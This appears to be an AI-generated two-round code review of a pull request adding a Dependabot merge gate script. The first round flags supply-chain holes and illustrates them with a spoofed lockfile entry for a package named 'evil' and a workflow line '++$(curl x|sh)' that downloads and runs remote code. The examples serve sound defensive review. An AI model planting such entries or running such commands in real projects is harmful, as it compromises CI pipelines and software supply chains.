# Review: fix/backend-dependabot-gate

**Reviewed by:** round 1: claude (claude/claude-sonnet-5-5); round 2: gemini (gemini/gemini-3.8-flash)  
**Checklist:** docs/REVIEW_CHECKLIST.md

## Round 1

_Reviewer: claude (claude/claude-sonnet-5-5; after opencode/deepseek-v4.1-flash-free: answer is not a readable review (needs '### Verdict' and tagged '### Findings'), opencode/mimo-v2.6-flash-free: answer is not a readable review (needs '### Verdict' and tagged '### Findings'), gemini/gemini-3.8-flash: exited with code 1: gemini failed: ServerError: 503 UNAVAILABLE. {'error': {'code': 503, 'message': 'This model is currently experiencing high demand. Spikes in demand are usually temporary. Please try again later.', 'status': 'UNAVAILABLE'}}) - origin/main...d76f483dc928 on 2026-12-09 13:49._

### Verdict
`changes requested`

### Findings
1. **[major]** scripts/dependabot_gate.py:~100 (`lockfile_problems`) — rule: security / supply chain (checklist section not opened). The expected registry URL is built from the entry's own `name` field, which the PR controls. Take `"node_modules/next": {"name": "evil", "resolved": "https://registry.npmjs.org/evil/-/evil-1.0.0.tgz", "integrity": "sha512-…"}`. It passes, because the check compares `resolved` to `evil` and never to the key `next`. That is the "another package under a known name" injection the docs say is refused. The tests only cover the case where `name` is absent. Fix: derive the expected name from the key (the last `node_modules/` segment). Accept a differing `name` only when the base commit's lockfile already has the same alias for that key. Alternatively, refuse any entry whose `name` differs from its key unless it is unchanged from the base. Add a test with `name` set.

2. **[major]** scripts/dependabot_gate.py:~76 (`changed_lines`) — rule: security gate. Header lines are filtered by `startswith(("+++", "---"))`, which also drops real content lines. An added line `++$(curl x|sh)` appears in the diff as `+++$(curl x|sh)`. If it sits inside an existing `run: |` block of a workflow, it is never checked against `_USES`, and it executes. A removed line starting with `--` has the same blind spot. Fix: parse hunks. Skip everything before the first `@@` and treat every later line starting with `+` or `-` as content. Add a test for that line.

3. **[minor]** scripts/dependabot_gate.py:~125 (`bot_only`) — rule: security gate. It trusts `%an`, which is free text, so any commit can claim to be `dependabot[bot]`. The CI step also checks `pull_request.user.login`, and `post_status` checks `p["user"]["login"]`, so the practical risk is a person pushing to a Dependabot branch. Fix: say in the docs that authorship is a sanity check only. Consider `%ae` against Dependabot's noreply address, or the signature status.

4. **[minor]** scripts/dependabot_gate.py:~42 (`_NPM`) — rule: security gate. The rule matches any `"key": "1.2.3"` line in `package.json`, not only entries under dependencies. A new dependency, or a changed `version` or `engines` value, also passes. A downgrade passes too, as the docs admit. The owner's diff read is the backstop, so this is acceptable, but `docs/SECURITY.md` should say that new packages are not blocked.

5. **[minor]** tests/test_dependabot_gate.py — rule: tests. `post_status`, `main` (exit codes 0, 3 and 2) and the `gh` plumbing have no tests. A fake `gh` that records the POST would cover the status-posting path.

### Notes
- Dependabot-triggered runs get a read-only `GITHUB_TOKEN` in several contexts. If that applies to `workflow_run` here, the status POST gets a 403. The gate then fails closed and is never green. The docs already plan to confirm this on the first Dependabot PR.
- The status stays `pending` forever if `Security` is path-filtered or skipped for a PR. `REQUIRED` treats a missing check as pending, so confirm both workflows always run on Dependabot PRs.
- The CI "Review gate" job goes green on an eligible PR even when the Dependabot status is red. Merge safety depends on the owner, or on making that status a required check in branch protection.
- I could not verify the pinned SHAs for `actions/checkout` v7.0.1 and `actions/setup-python` v7.1.0. The other workflows in the diff context still use tags such as `@v4`.
- I did not open `AGENTS.md` or `docs/REVIEW_CHECKLIST.md`, so the findings above do not cite checklist section numbers.

## Round 2

_Reviewer: gemini (gemini/gemini-3.8-flash) - origin/main...965c5a27dd94 on 2026-12-09 13:56._

### Verdict
approve

### Findings
None.

### Notes
- `scripts/dependabot_gate.py` (248 lines) and `tests/test_dependabot_gate.py` (292 lines) strictly observe the file and function size limits (all functions under 25 lines).
- Verification of lockfile packages against `https://registry.npmjs.org/<name>/-/` with `sha512` and alias comparison against the base commit cleanly prevents lockfile injection.
- Running the base branch's copy of `dependabot_gate.py` in CI and default branch in `workflow_run` prevents PR branches from modifying their own review rules.
